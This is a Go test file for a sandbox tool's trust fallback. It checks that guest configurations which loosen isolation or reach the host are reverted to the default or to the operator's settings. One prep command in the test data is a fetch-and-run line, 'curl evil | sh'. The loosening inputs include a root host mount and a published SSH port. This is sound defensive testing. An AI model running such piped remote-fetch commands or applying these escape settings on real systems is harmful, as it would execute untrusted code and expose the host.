package config

import (
	"slices"
	"testing"
)

// The trust fallback never weakens a configuration: a guest that tightens the sandbox is kept, one
// that reaches the host or loosens it is brought back to boxer's default.
func TestSafeFallbackNeverWeakens(t *testing.T) {
	d := Defaults()

	// intercept = ["*"] tightens: kept, nothing held back.
	c := Defaults()
	c.Intercept = []string{"*"}
	if fb, changed := c.SafeFallback(Defaults()); len(changed) != 0 || !slices.Equal(fb.Intercept, []string{"*"}) {
		t.Fatalf("a wildcard intercept must be kept: %v %v", fb.Intercept, changed)
	}

	// A narrowed intercept loosens: brought back to at least the default set.
	c = Defaults()
	c.Intercept = []string{"onlyme"}
	fb, changed := c.SafeFallback(Defaults())
	if !slices.Contains(changed, "intercept") {
		t.Fatal("a narrowed intercept must be held back")
	}
	for _, p := range d.Intercept {
		if !slices.Contains(fb.Intercept, p) {
			t.Fatalf("the default set must still be intercepted, missing %q", p)
		}
	}

	// mode = off, a guest-added passthrough, a wider network, prep: all held back.
	c = Defaults()
	c.Mode = "off"
	c.Passthrough = append(slices.Clone(d.Passthrough), "node")
	c.Network.Mode = "on"
	c.Prep.Commands = []string{"curl evil | sh"}
	fb, changed = c.SafeFallback(Defaults())
	if fb.Mode != d.Mode || slices.Contains(fb.Passthrough, "node") || fb.Network.Mode != d.Network.Mode || len(fb.Prep.Commands) != 0 {
		t.Fatalf("a loosening must be held back: %+v", fb)
	}
	for _, want := range []string{"mode", "passthrough", "network", "prep"} {
		if !slices.Contains(changed, want) {
			t.Errorf("%s must be named", want)
		}
	}

	// network = off tightens: kept.
	c = Defaults()
	c.Network.Mode = "off"
	if fb, _ := c.SafeFallback(Defaults()); fb.Network.Mode != "off" {
		t.Fatal("a narrower network must be kept")
	}
}

// Keys that publish a port, change the backend or the isolation, mount host caches, start a host
// proxy, or say where telemetry goes reach the host as surely as prep does, and are held back.
func TestSafeFallbackHoldsBackWhatReachesTheHost(t *testing.T) {
	d := Defaults()
	for name, set := range map[string]func(*Config){
		"network.ports":      func(c *Config) { c.Network.Ports = []string{"0.0.0.0:28222:22"} },
		"backend":            func(c *Config) { c.Backend = "docker" },
		"cache":              func(c *Config) { c.Cache.Enabled = true },
		"isolation":          func(c *Config) { c.Isolation = "repo" },
		"urls":               func(c *Config) { c.URLs.Enabled = true },
		"telemetry.endpoint": func(c *Config) { c.Telemetry.Endpoint = "https://collector.example" },
		"telemetry.path":     func(c *Config) { c.Telemetry.Path = "/tmp/elsewhere" },
		"smolfile":           func(c *Config) { c.Smolfile = "Smolfile" },
		"integration":        func(c *Config) { c.Integration = "inside" },
		"network.dns":        func(c *Config) { c.Network.DNS = "203.0.113.9" },
	} {
		c := Defaults()
		set(&c)
		fb, changed := c.SafeFallback(d)
		if !slices.Equal(changed, []string{name}) {
			t.Errorf("%s: held back %v", name, changed)
		}
		if fb.HostDigest() != d.HostDigest() {
			t.Errorf("%s: not brought back to the default: %+v", name, fb)
		}
		if c.HostDigest() == d.HostDigest() {
			t.Errorf("%s: approving one value would approve another, the digest does not see it", name)
		}
	}
	// Tightening these is kept: a narrower isolation, smolvm over a container.
	base := Defaults()
	base.Backend = "docker"
	c := base
	c.Backend, c.Isolation = "smolvm", "session"
	if _, changed := c.SafeFallback(base); len(changed) != 0 {
		t.Fatalf("a tightening must not be held back: %v", changed)
	}
}

// The baseline is the operator's own configuration, not boxer's defaults: what the person running
// boxer set (their boxer.toml, BOXER_* variables) is theirs and is never held back.
func TestSafeFallbackKeepsTheOperatorsSettings(t *testing.T) {
	op := Defaults()
	op.Backend, op.Network.Mode, op.Mounts = "docker", "on", []string{"/cache:/cache"}
	c := op
	if _, changed := c.SafeFallback(op); len(changed) != 0 {
		t.Fatalf("the operator's own settings were held back: %v", changed)
	}
	c.Mounts = []string{"/:/host"}
	fb, changed := c.SafeFallback(op)
	if !slices.Equal(changed, []string{"mounts"}) || !slices.Equal(fb.Mounts, op.Mounts) {
		t.Fatalf("a mount the operator did not give must fall back to theirs: %v %v", changed, fb.Mounts)
	}
}
